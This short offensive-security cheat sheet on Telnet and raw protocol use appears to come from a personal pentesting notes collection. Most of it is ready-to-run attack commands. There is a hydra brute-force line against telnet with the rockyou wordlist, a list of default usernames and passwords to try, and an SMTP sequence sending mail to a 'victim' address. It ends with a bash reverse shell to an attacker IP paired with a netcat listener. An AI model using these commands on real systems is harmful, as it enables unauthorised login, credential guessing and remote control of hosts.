# Telnet (23) & raw protocol talk

```bash
telnet <ip> <port>       # connect
# exit: Ctrl+] then type `quit`
```

## Brute force
```bash
hydra -l root -P rockyou.txt <ip> telnet
```

## Default creds to try
Users: `root`, `admin`, `user`, `guest`
Passwords: `root`, `admin`, `1234`, `password`, `guest`

## Talking to other services raw
```bash
# HTTP
telnet <ip> 80
GET / HTTP/1.1
Host: <ip>

# SMTP (25)
telnet <ip> 25
EHLO test.com
MAIL FROM: <you@example.com>
RCPT TO: <victim@example.com>
DATA
This is a test email.
.
```

## Reverse shell + listener
```bash
# on target
bash -i >& /dev/tcp/<your-ip>/4444 0>&1
# on attacker
nc -lvnp 4444
```

## Related
- [[../00-initial-enumeration]]
